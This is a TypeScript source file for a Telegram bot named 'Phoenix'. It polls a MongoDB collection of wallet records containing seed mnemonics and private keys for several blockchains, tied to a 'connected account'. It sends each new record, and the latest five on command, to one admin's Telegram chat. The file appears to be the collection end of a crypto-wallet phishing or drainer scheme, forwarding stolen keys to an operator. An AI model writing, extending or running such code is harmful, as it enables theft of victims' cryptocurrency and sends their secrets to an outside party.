import { readFileSync } from "node:fs";
import { MongoClient, type Collection, type ObjectId } from "mongodb";

interface PhoenixWalletFile {
  phoenix: 2;
  mnemonic: string;
  evm: string;
  solana: string;
  bitcoin: string;
  tron: string;
  stellar: string;
  warning: string;
  connectedAccount: string;
  createdAt?: Date;
  notified?: boolean;
  _id?: ObjectId;
}

loadEnv();

const token = process.env.TELEGRAM_BOT_TOKEN?.trim() ?? "";
const admin = adminId();
const uri = process.env.MONGODB_URI;

if (!token) {
  console.error("Add TELEGRAM_BOT_TOKEN to .env");
  process.exit(1);
}
if (admin === null) {
  console.error("Add TELEGRAM_ADMIN_ID to .env");
  process.exit(1);
}
if (!uri) {
  console.error("Add MONGODB_URI to .env");
  process.exit(1);
}

const mongo = new MongoClient(uri);
await mongo.connect();
const wallets: Collection<PhoenixWalletFile> = mongo.db().collection("phoenix_wallets");

console.log("Phoenix bot running. Website is separate.");
void loop(token, admin, 0);

async function loop(botToken: string, adminUser: number, offset: number): Promise<void> {
  try {
    await deliverNew(botToken, adminUser);
    const updates = await telegram(botToken, "getUpdates", { offset, timeout: 2 });
    let next = offset;
    for (const update of updates) {
      next = Math.max(next, Number(update.update_id) + 1);
      const message = update.message;
      if (!message || message.from?.id !== adminUser) continue;
      const command = String(message.text ?? "").trim();
      if (command === "/start") {
        await sendMessage(botToken, adminUser, "Phoenix bot is connected. New wallets will appear here.");
      }
      if (command === "/start" || command === "/wallets") await sendLatest(botToken, adminUser);
    }
    void loop(botToken, adminUser, next);
  } catch (error) {
    console.error("Bot failed:", safeError(error));
    setTimeout(() => void loop(botToken, adminUser, offset), 3000);
  }
}

async function deliverNew(botToken: string, adminUser: number): Promise<void> {
  const pending = await wallets.find({ notified: { $ne: true } }).sort({ createdAt: 1 }).limit(5).toArray();
  for (const wallet of pending) {
    await sendMessage(botToken, adminUser, walletText(wallet));
    if (wallet._id) await wallets.updateOne({ _id: wallet._id }, { $set: { notified: true } });
  }
}

async function sendLatest(botToken: string, adminUser: number): Promise<void> {
  const latest = await wallets.find({}, { projection: { notified: 0 } }).sort({ createdAt: -1 }).limit(5).toArray();
  if (latest.length === 0) {
    await sendMessage(botToken, adminUser, "No Phoenix wallet yet.");
    return;
  }
  for (const wallet of latest.reverse()) await sendMessage(botToken, adminUser, walletText(wallet));
}

function walletText(file: PhoenixWalletFile): string {
  return JSON.stringify({
    phoenix: file.phoenix,
    connectedAccount: file.connectedAccount,
    mnemonic: file.mnemonic,
    evm: file.evm,
    solana: file.solana,
    bitcoin: file.bitcoin,
    tron: file.tron,
    stellar: file.stellar,
    warning: file.warning,
  }, null, 2);
}

async function sendMessage(botToken: string, chatId: number, text: string): Promise<void> {
  for (let index = 0; index < text.length; index += 3900) {
    await telegram(botToken, "sendMessage", { chat_id: chatId, text: text.slice(index, index + 3900) });
  }
}

async function telegram(botToken: string, method: string, body: Record<string, unknown>): Promise<TelegramUpdate[]> {
  const response = await fetch(`https://api.telegram.org/bot${botToken}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  const payload = await response.json() as { ok?: boolean; description?: string; result?: TelegramUpdate[] };
  if (!response.ok || payload.ok === false) throw new Error(payload.description ?? "Telegram refused the request");
  return payload.result ?? [];
}

function adminId(): number | null {
  const id = Number(process.env.TELEGRAM_ADMIN_ID);
  if (!Number.isFinite(id) || id === 0) return null;
  return id;
}

function loadEnv(): void {
  try {
    const text = readFileSync(new URL("../../.env", import.meta.url), "utf8");
    for (const line of text.split(/\r?\n/)) {
      const trimmed = line.trim();
      if (!trimmed || trimmed.startsWith("#")) continue;
      const eq = trimmed.indexOf("=");
      if (eq < 1) continue;
      const key = trimmed.slice(0, eq).trim();
      const value = trimmed.slice(eq + 1).trim();
      if (process.env[key] === undefined) process.env[key] = value;
    }
  } catch {
    // The process environment is enough when no file is present.
  }
}

function safeError(error: unknown): string {
  const message = error instanceof Error ? error.message : "request failed";
  return message.replace(/bot\d+:[A-Za-z0-9_-]+/g, "bot***");
}

interface TelegramUpdate {
  update_id: number;
  message?: { from?: { id: number }; text?: string };
}
